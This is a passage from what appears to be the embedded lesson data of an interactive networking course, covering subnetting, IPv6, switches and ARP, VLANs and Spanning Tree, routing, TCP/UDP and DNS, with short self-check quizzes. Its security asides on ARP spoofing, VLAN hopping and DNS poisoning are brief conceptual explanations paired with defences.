<tr><td>50</td><td>64</td><td>/26</td><td>10.0.0.128/26</td><td>.129 – .190</td></tr>
<tr><td>20</td><td>32</td><td>/27</td><td>10.0.0.192/27</td><td>.193 – .222</td></tr>
<tr><td>2</td><td>4</td><td>/30</td><td>10.0.0.224/30</td><td>.225 – .226</td></tr>
</table></div>
<p>That leaves <code>10.0.0.228/30</code> through <code>10.0.0.255</code> free for growth.</p>`)}
${e("Route summarisation (supernetting)",`
<p>A router advertising <code>192.168.0.0/24</code>, <code>.1.0/24</code>, <code>.2.0/24</code> and <code>.3.0/24</code> can advertise one route instead: <code>192.168.0.0/22</code>. Line the addresses up in binary and keep the bits they share:</p>
<pre class="code">192.168.000000<span class="s">00</span>.0
192.168.000000<span class="s">01</span>.0
192.168.000000<span class="s">10</span>.0
192.168.000000<span class="s">11</span>.0
         ^^^^^^ 22 common bits →  <span class="k">192.168.0.0/22</span></pre>
<p>The global BGP table has over 1 million IPv4 routes; summarisation is what keeps it from being far bigger.</p>`)}
`,checks:[{after:"masks",q:"Which subnet mask is /24?",a:["255.255.0.0","255.255.255.0","255.255.255.255"],c:1,why:"24 ones = three full octets of 255, then 0."},{after:"rules",q:"Where can /26 subnets start?",a:[".0, .64, .128, .192",".0, .26, .52, .78","Anywhere"],c:0,why:"A /26 is 64 addresses, so subnets start at multiples of 64."},{after:"why-subnet",q:"What is a good reason to subnet?",a:["Separate guests, cameras and servers with a firewall in between","Get more public IP addresses","Make Wi‑Fi faster"],c:0,why:"Separate subnets give smaller broadcast domains and places to filter traffic."}],quiz:[{q:"How many usable hosts does a /27 have?",a:["32","30","62","14"],c:1,why:"2^(32−27) = 32 addresses, minus network and broadcast = 30."},{q:"What is the network address of 10.1.1.77/26?",a:["10.1.1.0","10.1.1.64","10.1.1.76","10.1.1.128"],c:1,why:"/26 blocks are 64 wide: .0, .64, .128, .192. 77 falls in .64–.127."},{q:"Which mask equals /20?",a:["255.255.240.0","255.255.255.240","255.255.224.0","255.240.0.0"],c:0,why:"20 bits = 8 + 8 + 4, and 11110000 = 240 in the third octet."}]},{id:"ipv6",level:"core",icon:"6️⃣",color:"#4cc9ff",minutes:12,title:"IPv6 in depth",summary:"128-bit addresses, how to shorten them, SLAAC and living in a dual-stack world.",body:`
<h2 id="why6">Why IPv6?</h2>
<p>IPv4 has about 4.3 billion addresses, and they ran out years ago. NAT stretched them, but at a cost: devices can’t reach each other directly, and ISPs need giant carrier-grade NAT boxes. <strong>IPv6</strong> uses <strong>128-bit</strong> addresses, which is 340 undecillion (3.4×10<sup>38</sup>), enough to give every device a globally unique address again.</p>
${t("IPv4 is a city that ran out of house numbers, so whole apartment blocks share one number and a doorman (NAT) sorts the mail. IPv6 gives every apartment its own number again, with plenty left over for every grain of sand.")}

<h2 id="notation">Writing addresses</h2>
<p>An IPv6 address is 8 groups of 4 hex digits: <code>2001:0db8:0000:0000:0000:ff00:0042:8329</code>. Two rules make it shorter:</p>
<ol>
<li>Drop <strong>leading zeros</strong> in each group: <code>0db8</code> → <code>db8</code>, <code>0000</code> → <code>0</code>.</li>
<li>Replace <strong>one</strong> run of all-zero groups with <code>::</code>, the longest run (or the first if tied).</li>
</ol>
<p>Result: <code>2001:db8::ff00:42:8329</code>. Try the converter, then the drill:</p>
<div data-widget="ipv6"></div>
${o("<code>::</code> may appear only once, otherwise nobody could tell how many zeros each one hides. <code>2001::1::2</code> is invalid.")}

<h2 id="types">Address types</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Prefix</th><th>Type</th><th>IPv4 cousin</th></tr>
<tr><td><code>2000::/3</code></td><td>Global unicast (public)</td><td>public addresses</td></tr>
<tr><td><code>fe80::/10</code></td><td>Link-local, on every interface, never routed</td><td>169.254.0.0/16</td></tr>
<tr><td><code>fc00::/7</code></td><td>Unique local (private)</td><td>10/8, 192.168/16</td></tr>
<tr><td><code>ff00::/8</code></td><td>Multicast (there is no broadcast in IPv6)</td><td>224.0.0.0/4</td></tr>
<tr><td><code>::1</code></td><td>Loopback</td><td>127.0.0.1</td></tr>
</table></div>
<p>A LAN almost always gets a <strong>/64</strong>: the first 64 bits are the network, the last 64 the <strong>interface ID</strong>. ISPs typically hand a home a /56 or /48, which is 256 or 65 536 LANs.</p>

<h2 id="slaac">Getting an address: SLAAC</h2>
<p>IPv6 hosts can configure themselves with no DHCP server. The router sends <strong>Router Advertisements</strong> (“this LAN is 2001:db8:ab:1::/64, I’m your gateway”), and the host builds its own interface ID. That ID can come from the MAC (EUI-64, see the widget tab) or, today usually, from random <em>privacy addresses</em> that change regularly. <strong>Neighbor Discovery</strong> (ICMPv6) replaces ARP, and <strong>DAD</strong> (duplicate address detection) makes sure nobody else uses the same address.</p>

${e("Dual stack and Happy Eyeballs",`
<p>Most networks run IPv4 and IPv6 side by side (<strong>dual stack</strong>). When a name has both A and AAAA records, the browser races them: it starts IPv6 first and, if that hasn’t connected after ~250 ms, also tries IPv4, then keeps the winner. That’s <strong>Happy Eyeballs</strong> (RFC 8305). It’s why a half-broken IPv6 setup doesn’t make the web feel slow.</p>
<p>Mobile carriers often run <strong>IPv6-only</strong> with <strong>NAT64/DNS64</strong>: when an app asks for a site with only an IPv4 address, DNS64 makes up an IPv6 address inside <code>64:ff9b::/96</code> and a NAT64 gateway translates.</p>`)}
${e("The IPv6 header: simpler and faster",`
<p>The IPv6 header has a fixed 40 bytes and fewer fields than IPv4: no header checksum (layer 2 and 4 already check), and no fragmentation by routers (only the sender fragments, using Path MTU Discovery). Options move into <strong>extension headers</strong> chained by the <em>Next Header</em> field. <em>Hop Limit</em> replaces TTL. The minimum MTU is 1280 bytes.</p>
<pre class="code">| Version | Traffic Class | Flow Label            |
| Payload Length   | <span class="k">Next Header</span> | <span class="n">Hop Limit</span> |
| <span class="s">Source Address (128 bits)</span>                   |
| <span class="s">Destination Address (128 bits)</span>              |</pre>`)}
`,checks:[{after:"why6",q:"Why was IPv6 created?",a:["IPv4 is too slow","IPv4 ran out of addresses","IPv4 has no encryption"],c:1,why:"4.3 billion IPv4 addresses were not enough; NAT only stretched them."},{after:"notation",q:"Why is 2001::1::2 invalid?",a:["Too many digits","IPv6 has no 1s",":: may appear only once"],c:2,why:"With two :: nobody could tell how many zero groups each one hides."},{after:"types",q:"Which addresses start with fe80:: and are never routed?",a:["Link-local","Global unicast","Multicast"],c:0,why:"Every IPv6 interface has a link-local address for its own segment only."},{after:"slaac",q:"How does an IPv6 host get an address without a DHCP server?",a:["It asks DNS","The router’s advertisement gives the prefix and the host builds the rest","It copies its neighbour’s"],c:1,why:"SLAAC: the prefix comes from a Router Advertisement, the interface ID is made by the host."}],quiz:[{q:"What is the correct short form of 2001:0db8:0000:0000:0001:0000:0000:0001?",a:["2001:db8::1::1","2001:db8::1:0:0:1","2001:db8:0:0:1::1","2001:db8::10:0:1"],c:1,why:"Both zero runs are 2 groups long; the first one gets the :: and the second stays as 0:0."},{q:"Which IPv6 feature replaces ARP?",a:["DHCPv6","Neighbor Discovery (ICMPv6)","Happy Eyeballs","NAT64"],c:1,why:"Neighbor Discovery uses ICMPv6 multicast messages to find link-layer addresses."},{q:"How big is a typical IPv6 LAN subnet?",a:["/24","/48","/64","/128"],c:2,why:"A /64 is standard: 64 bits of network and 64 bits of interface ID, which SLAAC needs."}]},{id:"switching",level:"core",icon:"🔀",color:"#ff5c9a",minutes:10,title:"Ethernet, switches & ARP",summary:"MAC addresses, how switches learn, and how IPs map to MACs.",body:`
<h2 id="mac">MAC addresses</h2>
<p>Every network interface has a 48‑bit <strong>MAC address</strong>, written like <code>3c:22:fb:9a:10:4e</code>. The first 24 bits identify the manufacturer (the OUI). MACs only matter on the <strong>local link</strong> — they never leave your LAN.</p>

<h2 id="switch">How a switch learns</h2>
<p>A <strong>switch</strong> forwards Ethernet frames between ports. It starts knowing nothing. Each time a frame arrives, it notes "<em>source MAC X lives on port P</em>" in its <strong>MAC address table</strong>. To forward:</p>
<ol>
<li>If the destination MAC is in the table → send it out that one port (<strong>forward</strong>).</li>
<li>If it's unknown → send it out every port except the incoming one (<strong>flood</strong>).</li>
<li>If the destination is the broadcast <code>ff:ff:ff:ff:ff:ff</code> → flood.</li>
</ol>
<p>Pick a sender and a receiver below and watch the table fill up.</p>
<div data-widget="switch"></div>
${t('A switch is a receptionist in a new office. The first time a letter comes for "Alice", they shout it down every hallway. But they notice which hallway Alice’s own letters come from, and next time walk straight there.')}

<h2 id="arp">ARP: from IP to MAC</h2>
<p>Your laptop knows the <em>IP</em> it wants to reach, but Ethernet needs a <em>MAC</em>. <strong>ARP</strong> (Address Resolution Protocol) solves this: it broadcasts "<em>Who has 192.168.1.20? Tell 192.168.1.10</em>". The owner replies directly with its MAC, and both sides cache the answer in an <strong>ARP table</strong>. Check yours with <code>arp -a</code>.</p>
${s("If the destination is <em>outside</em> your subnet, you ARP for the <strong>default gateway’s</strong> MAC, not the final server’s. The frame goes to the router; the IP packet inside is still addressed to the server.")}

<h2 id="hub-switch-router">Hub vs switch vs router</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Device</th><th>Layer</th><th>Decides using</th><th>Behaviour</th></tr>
<tr><td>Hub</td><td>1</td><td>Nothing</td><td>Repeats every bit to every port (one collision domain)</td></tr>
<tr><td>Switch</td><td>2</td><td>MAC table</td><td>Forwards frames to the right port; floods broadcasts</td></tr>
<tr><td>Router</td><td>3</td><td>Routing table</td><td>Connects different IP networks; blocks broadcasts</td></tr>
</table></div>

${e("VLANs: many LANs on one switch",`
<p>A <strong>VLAN</strong> splits a physical switch into several logical ones — guests on VLAN 20 can't see servers on VLAN 10 at layer 2. Between switches, a <strong>trunk</strong> link carries many VLANs by adding a 4‑byte <strong>802.1Q tag</strong> with a 12‑bit VLAN ID (1–4094) to each frame. To get from one VLAN to another you need a router (or a layer‑3 switch) — which is exactly where you put firewall rules.</p>`)}
${e("Loops, broadcast storms and Spanning Tree",`
<p>Redundant links between switches create <strong>loops</strong>. Ethernet frames have no TTL, so a single broadcast would circle forever, multiplying until the network melts (a <em>broadcast storm</em>). <strong>STP</strong> (Spanning Tree Protocol, 802.1D) elects a <em>root bridge</em> and blocks just enough ports to make the topology a loop‑free tree; if a link fails, a blocked port is unblocked. Rapid STP (802.1w) converges in about a second instead of 30–50. Modern data centres avoid STP entirely with routed layer‑3 fabrics.</p>`)}
${e("ARP spoofing — why the LAN is not automatically trusted",`
<p>ARP has no authentication: anyone can send "<em>192.168.1.1 is at aa:bb:cc...</em>". An attacker can poison caches and sit in the middle of traffic. Defences include <strong>Dynamic ARP Inspection</strong> on switches (validates ARP against DHCP leases), port security, and — most importantly — end‑to‑end encryption (TLS) so a man‑in‑the‑middle sees only ciphertext.</p>`)}
`,checks:[{after:"mac",q:"How far does a MAC address travel?",a:["Across the whole Internet","Only on the local link","Only inside the laptop"],c:1,why:"Routers replace the frame at every hop; MACs never leave the LAN."},{after:"switch",q:"How does a switch learn where a device is?",a:["From the source MAC of frames it receives","From DNS","The admin types it in"],c:0,why:"Each incoming frame tells it: “this MAC lives behind this port”."},{after:"arp",q:"You send to a server outside your subnet. Whose MAC do you ARP for?",a:["The server’s","The DNS server’s","The default gateway’s"],c:2,why:"The frame only goes to the next hop, your router; the IP packet inside still names the server."},{after:"hub-switch-router",q:"Which device connects different IP networks and stops broadcasts?",a:["Hub","Switch","Router"],c:2,why:"Routers work at layer 3 and don’t forward broadcasts."}],quiz:[{q:"What does a switch do with a frame for an unknown destination MAC?",a:["Drops it","Floods it out all other ports","Sends it to the router","Asks DNS"],c:1,why:"Unknown unicast is flooded; the reply then teaches the switch where that MAC lives."},{q:"What does ARP map?",a:["Hostnames to IPs","IPs to MAC addresses","Ports to processes","MACs to VLANs"],c:1,why:"ARP resolves a next-hop IPv4 address to the MAC address needed to build the Ethernet frame."},{q:"Your PC (192.168.1.10/24) sends to 8.8.8.8. Whose MAC goes in the frame?",a:["8.8.8.8’s","The default gateway’s","The broadcast MAC","Your own"],c:1,why:"8.8.8.8 is off-subnet, so the frame is addressed to the router (default gateway)."}]},{id:"vlans",level:"core",icon:"🌳",color:"#ff5c9a",minutes:11,title:"VLANs & Spanning Tree",summary:"Split one switch into many networks, and keep redundant links from melting the LAN.",body:`
<h2 id="vlan">VLANs: many LANs, one switch</h2>
<p>A <strong>VLAN</strong> (virtual LAN) splits a switch into separate broadcast domains. Ports in VLAN 10 (staff) can’t see frames from VLAN 20 (guests) at layer 2, as if they were plugged into different switches. To talk across VLANs, traffic must go through a router or layer-3 switch, which is exactly where you put firewall rules.</p>
${t("One office building, but floors with separate key cards: everyone shares the elevator (the switch hardware), yet guests can only get off on the guest floor.")}

<h2 id="trunks">Access ports and trunks</h2>
<ul>
<li>An <strong>access port</strong> belongs to one VLAN. The PC on it doesn’t even know VLANs exist.</li>
<li>A <strong>trunk</strong> links switches and carries many VLANs. Each frame gets a 4-byte <strong>802.1Q tag</strong> with a 12-bit VLAN ID (1–4094), so the next switch knows which VLAN it belongs to.</li>
</ul>

<h2 id="loops">Redundancy creates loops</h2>
<p>For reliability you wire switches in a ring or mesh. But Ethernet frames have <strong>no TTL</strong>: a broadcast in a loop circles forever, and every switch floods a fresh copy out of all its ports. Within seconds the network is saturated. This is a <strong>broadcast storm</strong>. Try it: send a broadcast with Spanning Tree off, then turn it on.</p>
<div data-widget="vlan"></div>

<h2 id="stp">Spanning Tree Protocol</h2>
<p><strong>STP</strong> (802.1D) makes a looped topology behave like a tree:</p>
<ol>
<li>Switches elect a <strong>root bridge</strong> (lowest bridge ID = priority + MAC).</li>
<li>Every other switch picks its best path to the root (its <em>root port</em>).</li>
<li>Each link segment gets one forwarding <em>designated port</em>. Every remaining port is <strong>blocked</strong>.</li>
</ol>
<p>The blocked links stay physically connected as spares. If an active link fails, STP recalculates and unblocks a backup.</p>
${s("Turning on VLANs and STP together in the lab shows the two jobs side by side: VLANs decide <em>who</em> receives a broadcast, STP makes sure each one receives it <em>exactly once</em>.")}

${e("Rapid STP, PortFast and BPDU Guard",`
<p>Classic STP takes 30–50 seconds to converge (listening → learning → forwarding). <strong>RSTP</strong> (802.1w) uses a handshake between neighbours and converges in about a second. <strong>PortFast</strong> lets access ports to PCs skip the waiting. <strong>BPDU Guard</strong> shuts a PortFast port down if a switch suddenly appears on it, so someone plugging a cheap switch into the wall can’t become root bridge.</p>`)}
${e("VLAN hopping and why native VLAN 1 is dangerous",`
<p>On a trunk, one <em>native VLAN</em> is sent untagged. An attacker on that VLAN can craft a frame with <strong>two</strong> 802.1Q tags: the first switch strips the outer (native) tag and forwards the frame, still tagged with the victim VLAN, over the trunk. Defences: never use VLAN 1, set the native VLAN to an unused ID, and turn off automatic trunk negotiation (DTP) on access ports.</p>`)}
${e("Data centres: no STP at all",`
<p>Modern data centres avoid blocking half their links. They use a <strong>leaf-spine</strong> design with routed layer-3 links everywhere and <strong>ECMP</strong> to use every path at once. Tenants get isolated networks through overlays like <strong>VXLAN</strong>, which carries layer-2 frames inside UDP with a 24-bit ID, so 16 million segments instead of 4094 VLANs.</p>`)}
`,checks:[{after:"vlan",q:"How do devices in VLAN 10 reach devices in VLAN 20?",a:["Directly through the switch","Through a router or layer-3 switch","Not at all, ever"],c:1,why:"VLANs are separate broadcast domains; crossing them needs routing, which is where firewalls go."},{after:"trunks",q:"What does a trunk port carry?",a:["Many VLANs, each frame tagged with its VLAN ID","Exactly one VLAN","Only broadcasts"],c:0,why:"The 802.1Q tag tells the next switch which VLAN a frame belongs to."},{after:"loops",q:"Why can a loop take down a switched network in seconds?",a:["Ethernet frames have no TTL, so broadcasts circle forever","Switches overheat","IP addresses run out"],c:0,why:"Every switch floods every copy again: a broadcast storm."},{after:"stp",q:"Which switch becomes the STP root bridge?",a:["The one with the most ports","The one with the lowest bridge ID","The newest one"],c:1,why:"Bridge ID = priority + MAC; the lowest wins."}],quiz:[{q:"Why does a loop between switches cause a broadcast storm?",a:["Switches have too little memory","Ethernet frames have no TTL, so copies circle and multiply forever","VLAN tags get corrupted","IP addresses collide"],c:1,why:"Without a hop limit, flooded broadcasts loop endlessly and every switch adds more copies."},{q:"What does an 802.1Q tag carry?",a:["The IP address","A 12-bit VLAN ID","The TTL","The MAC table"],c:1,why:"The 4-byte tag holds priority bits and a 12-bit VLAN ID (1–4094)."},{q:"What does STP do with redundant links?",a:["Deletes them","Blocks some ports so the topology becomes a tree","Load-balances across all of them","Converts them to trunks"],c:1,why:"STP blocks just enough ports to remove loops, and keeps them as backups."}]},{id:"routing",level:"core",icon:"🧭",color:"#5cf2c2",minutes:12,title:"Routing",summary:"Routing tables, longest-prefix match, shortest paths and BGP.",body:`
<h2 id="routers">What a router does</h2>
<p>A <strong>router</strong> connects networks. For every packet it reads the destination IP, looks it up in its <strong>routing table</strong>, decrements the TTL, and sends the packet out the chosen interface toward the <strong>next hop</strong>. It repeats this millions of times per second.</p>
<h3>Longest prefix match</h3>
<p>Several routes may match a destination. The router picks the <strong>most specific</strong> one — the longest prefix. The <code>0.0.0.0/0</code> <strong>default route</strong> matches everything, so it's the last resort.</p>
<div data-widget="lpm"></div>

<h2 id="dynamic">Building tables automatically</h2>
<p>Small networks use <strong>static routes</strong> typed by an admin. Bigger ones use <strong>routing protocols</strong> so routers learn paths and react to failures:</p>
<ul>
<li><strong>Distance vector</strong> (RIP): routers tell neighbours "I can reach X in N hops". Simple, slow to converge.</li>
<li><strong>Link state</strong> (OSPF, IS‑IS): every router floods a map of its links, then each runs <strong>Dijkstra's</strong> shortest path algorithm on the full map.</li>
<li><strong>Path vector</strong> (BGP): between organisations on the Internet; chooses routes by policy, not just distance.</li>
</ul>
<p>Below is a link‑state network. Drag the costs, cut links, and watch Dijkstra recompute the shortest path tree from the source.</p>
<div data-widget="dijkstra"></div>
${t('Distance vector is asking strangers for directions ("the station is 3 streets that way"). Link state is everyone sharing their own street map so you can plan the route yourself.')}

<h2 id="traceroute">Seeing routes: traceroute</h2>
<p><code>traceroute</code> (or <code>tracert</code> on Windows) sends packets with TTL = 1, 2, 3… Each router that decrements TTL to 0 sends back an ICMP "Time Exceeded" message — revealing itself. That's how you map the path to a server hop by hop.</p>
<pre class="code"><span class="k">$</span> traceroute example.com
 1  192.168.1.1      1.2 ms   <span class="c"># your home router</span>
 2  10.42.0.1        8.9 ms   <span class="c"># ISP access network</span>
 3  core1.par.isp    9.5 ms
 4  ix.paris.net    10.1 ms   <span class="c"># Internet exchange</span>
 5  93.184.215.14   18.7 ms   <span class="c"># destination</span></pre>
<p>Want to <em>be</em> the packet? Play <a href="#/play/runner">Packet Runner 3D</a>.</p>

${e("BGP: the routing protocol that holds the Internet together",`
<p>Each organisation running its own network is an <strong>Autonomous System</strong> with a number (AS15169 is Google, AS13335 is Cloudflare). BGP routers exchange <em>prefixes</em> together with the <strong>AS path</strong> — the list of networks the route passed through. The path prevents loops (reject any route containing your own AS) and drives policy.</p>
<p>Route selection is governed by business relationships: prefer routes from <em>customers</em> (they pay you), then <em>peers</em> (free exchange), then <em>providers</em> (you pay them). Only after policy come tie‑breakers like shortest AS path.</p>
<p>Because BGP trusts what neighbours announce, mistakes propagate: a <strong>route leak</strong> or <strong>hijack</strong> can blackhole big chunks of the Internet. <strong>RPKI</strong> lets networks cryptographically sign which AS may originate which prefix, and routers increasingly drop invalid announcements.</p>`)}
${e("Dijkstra in code",`
<pre class="code"><span class="k">function</span> dijkstra(graph, src) {
  <span class="k">const</span> dist = {}, prev = {}, todo = <span class="k">new</span> Set(Object.keys(graph));
  <span class="k">for</span> (<span class="k">const</span> v <span class="k">of</span> todo) dist[v] = Infinity;
  dist[src] = <span class="n">0</span>;
  <span class="k">while</span> (todo.size) {
    <span class="c">// take the closest unvisited node</span>
    <span class="k">const</span> u = [...todo].reduce((a, b) => dist[a] &lt; dist[b] ? a : b);
    todo.delete(u);
    <span class="k">for</span> (<span class="k">const</span> [v, cost] <span class="k">of</span> Object.entries(graph[u])) {
      <span class="k">if</span> (dist[u] + cost &lt; dist[v]) { dist[v] = dist[u] + cost; prev[v] = u; }
    }
  }
  <span class="k">return</span> { dist, prev };
}</pre>
<p>Real routers use a priority queue (O((V+E) log V)) and incremental SPF so a single link change doesn't recompute everything.</p>`)}
${e("ECMP, anycast and how big sites balance traffic",`
<p>When two paths tie on cost, routers use <strong>ECMP</strong> (equal‑cost multipath), hashing each flow's 5‑tuple so a connection's packets stay on one path (avoiding reordering). <strong>Anycast</strong> announces the <em>same</em> IP prefix from many locations; BGP naturally delivers you to the nearest one — that's how <code>1.1.1.1</code> and root DNS servers answer from hundreds of cities with one address.</p>`)}
`,checks:[{after:"routers",q:"When does a router use the 0.0.0.0/0 route?",a:["For every packet first","Only for local traffic","When no more specific route matches"],c:2,why:"The default route matches everything, so it is the last resort."},{after:"dynamic",q:"In which kind of protocol does every router know the full map?",a:["Distance vector (RIP)","Link state (OSPF)","Static routes"],c:1,why:"Link-state routers flood their links, then each runs Dijkstra on the whole map."},{after:"traceroute",q:"Which message reveals each router to traceroute?",a:["ICMP “Time Exceeded”","A DNS answer","A TCP SYN"],c:0,why:"When TTL hits 0, the router reports back and thereby shows its address."}],quiz:[{q:"Routes 10.0.0.0/8, 10.1.0.0/16 and 10.1.2.0/24 all exist. Where does 10.1.2.9 go?",a:["10.0.0.0/8","10.1.0.0/16","10.1.2.0/24","The default route"],c:2,why:"Longest prefix match: /24 is the most specific matching route."},{q:"Which algorithm does OSPF use to compute paths?",a:["Bellman-Ford","Dijkstra","Round robin","Spanning tree"],c:1,why:"Link-state protocols like OSPF and IS-IS run Dijkstra’s shortest-path-first algorithm."},{q:"How does traceroute discover each hop?",a:["It asks DNS","It increments TTL and reads ICMP Time Exceeded replies","It reads the routing table remotely","It uses ARP"],c:1,why:"Each router that drops a TTL-expired packet replies with ICMP Time Exceeded, revealing itself."}]},{id:"tcp-udp",level:"core",icon:"🤝",color:"#8b7bff",minutes:14,title:"TCP & UDP",summary:"Ports, the three-way handshake, reliability, flow & congestion control.",body:`
<h2 id="ports">Ports: which program?</h2>
<p>IP gets data to the right <em>machine</em>. The transport layer gets it to the right <em>program</em> using <strong>port numbers</strong> (0–65535). A web server listens on 443, SSH on 22, DNS on 53. Your browser uses a random high <strong>ephemeral port</strong> on its side. A connection is identified by the <strong>5‑tuple</strong>: protocol, source IP, source port, destination IP, destination port.</p>

<h2 id="udp-vs-tcp">UDP vs TCP</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>UDP</th><th>TCP</th></tr>
<tr><td>Connection</td><td>None — just send</td><td>Handshake first</td></tr>
<tr><td>Reliability</td><td>Best effort; may lose, duplicate or reorder</td><td>Every byte arrives once, in order</td></tr>
<tr><td>Header</td><td>8 bytes</td><td>20–60 bytes</td></tr>
<tr><td>Flow / congestion control</td><td>No</td><td>Yes</td></tr>
<tr><td>Used by</td><td>DNS, games, VoIP, video calls, QUIC</td><td>Web (HTTP/1.1, 2), email, SSH, file transfer</td></tr>
</table></div>
${t('UDP is shouting across a room: fast, no setup, but if someone misses a word, too bad. TCP is a phone call where you confirm "got it?" after every sentence and repeat what was missed.')}

<h2 id="handshake">The three-way handshake & reliable delivery</h2>
<p>TCP numbers every byte with a <strong>sequence number</strong>. Before sending data, both sides agree on starting numbers with a handshake: <strong>SYN → SYN‑ACK → ACK</strong>. The receiver acknowledges data it got; if an ACK doesn't arrive before a timeout, the sender <strong>retransmits</strong>. Crank up the packet loss and watch TCP recover.</p>
<div data-widget="tcp"></div>

<h2 id="windows">Flow control & sliding windows</h2>
<p>Waiting for an ACK after every segment would be painfully slow on long paths. TCP keeps a <strong>window</strong> of segments in flight. The receiver advertises how much buffer it has (<strong>rwnd</strong>, flow control) and the sender also limits itself to a <strong>congestion window</strong> (<strong>cwnd</strong>) so it doesn't overwhelm the network.</p>

${e("Congestion control: slow start, AIMD, CUBIC and BBR",`
<p>TCP probes for available bandwidth:</p>
<ol>
<li><strong>Slow start</strong>: cwnd starts small (10 segments today) and <em>doubles</em> every RTT — exponential growth.</li>
<li>At the slow‑start threshold, switch to <strong>congestion avoidance</strong>: add ~1 segment per RTT (additive increase).</li>
<li>On loss, <strong>multiplicatively decrease</strong> (halve) cwnd. That's <strong>AIMD</strong> — and it's what makes many flows converge to a fair share.</li>
</ol>
<div data-widget="cwnd"></div>
<p>Linux defaults to <strong>CUBIC</strong>, which grows cwnd as a cubic function of time since the last loss to fill fat pipes quickly. Google's <strong>BBR</strong> instead models the path's bottleneck bandwidth and RTT, aiming to keep queues short — loss is not treated as the main congestion signal.</p>`)}
${e("Closing connections, TIME_WAIT and the TCP state machine",`
<p>Closing takes four segments because each direction is shut independently: <strong>FIN → ACK</strong>, then <strong>FIN → ACK</strong> the other way. The side that closes first enters <strong>TIME_WAIT</strong> for 2×MSL (often 60 s) so stray old segments can't corrupt a new connection with the same 5‑tuple. Busy proxies with thousands of short connections can run out of ephemeral ports because of it.</p>
<pre class="code">CLOSED → SYN_SENT → ESTABLISHED → FIN_WAIT_1 → FIN_WAIT_2 → TIME_WAIT → CLOSED   <span class="c"># client</span>
LISTEN → SYN_RCVD → ESTABLISHED → CLOSE_WAIT → LAST_ACK → CLOSED                 <span class="c"># server</span></pre>
<p>A <strong>RST</strong> segment aborts a connection immediately — what you get when you connect to a closed port.</p>`)}
${e("QUIC: TCP’s replacement built on UDP",`
<p>TCP has <strong>head‑of‑line blocking</strong>: one lost segment stalls all data behind it, even for unrelated HTTP/2 streams. And its handshake plus TLS costs 2–3 round trips. <strong>QUIC</strong> runs over UDP, encrypts almost everything (including transport headers), multiplexes independent streams so loss on one doesn't block others, and combines the transport and TLS 1.3 handshakes into 1 RTT (0‑RTT for resumed connections). Connections survive IP changes (Wi‑Fi → 4G) via connection IDs. HTTP/3 is HTTP over QUIC.</p>`)}
`,checks:[{after:"ports",q:"What gets data to the right program on a machine?",a:["The IP address","The port number","The MAC address"],c:1,why:"IP finds the machine, the port finds the program (443 web, 22 SSH)."},{after:"udp-vs-tcp",q:"Which protocol has no handshake and no guaranteed delivery?",a:["UDP","TCP","Both"],c:0,why:"UDP just sends; reliability is up to the application, if it needs any."},{after:"handshake",q:"What does TCP do when an ACK doesn’t arrive in time?",a:["Gives up the connection","Sends the data again","Switches to UDP"],c:1,why:"After the timeout the sender retransmits the unacknowledged data."},{after:"windows",q:"Who sets rwnd, the flow-control window?",a:["The receiver, from its free buffer","The sender","The routers on the way"],c:0,why:"The receiver advertises how much it can take; cwnd is the sender’s own limit for the network."}],quiz:[{q:"What is the order of the TCP handshake?",a:["ACK, SYN, SYN-ACK","SYN, SYN-ACK, ACK","SYN, ACK, FIN","HELLO, OK, GO"],c:1,why:"Client sends SYN, server replies SYN-ACK, client confirms with ACK."},{q:"Why do online games often prefer UDP?",a:["It’s encrypted","Old data is useless — waiting for retransmissions adds lag","It has bigger packets","Routers prioritise it"],c:1,why:"A position update from 200 ms ago is worthless; it’s better to just use the next one than stall for a retransmit."},{q:"In TCP congestion control, what happens to cwnd on packet loss (classic Reno)?",a:["It doubles","It is roughly halved","It stays the same","It is set to rwnd"],c:1,why:"AIMD: additive increase, multiplicative decrease — cwnd is cut (halved) on loss."}]},{id:"dns",level:"apps",icon:"📇",color:"#ffd166",minutes:10,title:"DNS: the Internet’s phone book",summary:"How names become IP addresses through a hierarchy of servers and caches.",body:`
<h2 id="why-dns">Why DNS exists</h2>
<p>Humans remember <code>wikipedia.org</code>; routers need <code>185.15.58.224</code>. The <strong>Domain Name System</strong> is a distributed, hierarchical database that translates names to addresses (and much more). It's so central that "it's always DNS" is a running joke among engineers.</p>

<h2 id="hierarchy">The hierarchy</h2>
<p>Names are read right to left: the invisible root <code>.</code>, then a <strong>top‑level domain</strong> (<code>org</code>), then the domain (<code>wikipedia</code>), then optional subdomains (<code>en</code>). Each level <strong>delegates</strong> authority to the next. No server knows everything — but each knows who to ask next.</p>

<h2 id="resolution">Resolution, step by step</h2>
<p>Your device asks a <strong>recursive resolver</strong> (your ISP's, or <code>1.1.1.1</code>/<code>8.8.8.8</code>). If the answer isn't cached, the resolver walks the tree: root → TLD → authoritative server. Step through it below; then run it again to see caching.</p>
<div data-widget="dns"></div>
${t('The resolver is a librarian. Ask for "en.wikipedia.org" and they go to the main catalogue (root) — "try the .org section", then the .org shelf — "Wikipedia has their own room", and finally Wikipedia’s room has the exact book. Next time someone asks, the librarian remembers.')}

<h2 id="records">Record types</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Type</th><th>Meaning</th><th>Example</th></tr>
<tr><td>A</td><td>IPv4 address</td><td><code>example.com → 93.184.215.14</code></td></tr>
<tr><td>AAAA</td><td>IPv6 address</td><td><code>example.com → 2606:2800:21f:cb07::1</code></td></tr>
<tr><td>CNAME</td><td>Alias to another name</td><td><code>www → example.com</code></td></tr>
<tr><td>MX</td><td>Mail server for the domain</td><td><code>10 mail.example.com</code></td></tr>
<tr><td>NS</td><td>Authoritative name servers</td><td><code>a.iana-servers.net</code></td></tr>
<tr><td>TXT</td><td>Free text (SPF, verification)</td><td><code>"v=spf1 -all"</code></td></tr>
</table></div>
<p>Every record has a <strong>TTL</strong> — how many seconds resolvers may cache it. Low TTLs allow quick changes; high TTLs mean fewer queries.</p>
<pre class="code"><span class="k">$</span> dig +short example.com A
93.184.215.14
<span class="k">$</span> dig +trace example.com   <span class="c"># watch the full delegation chain</span></pre>

${e("DNS security: spoofing, DNSSEC, DoH and DoT",`
<p>Classic DNS is plain UDP on port 53: anyone on the path can read your queries, and an attacker who guesses the 16‑bit query ID and source port can inject a fake answer (<strong>cache poisoning</strong>; the 2008 Kaminsky attack made this practical until source‑port randomisation).</p>
<ul>
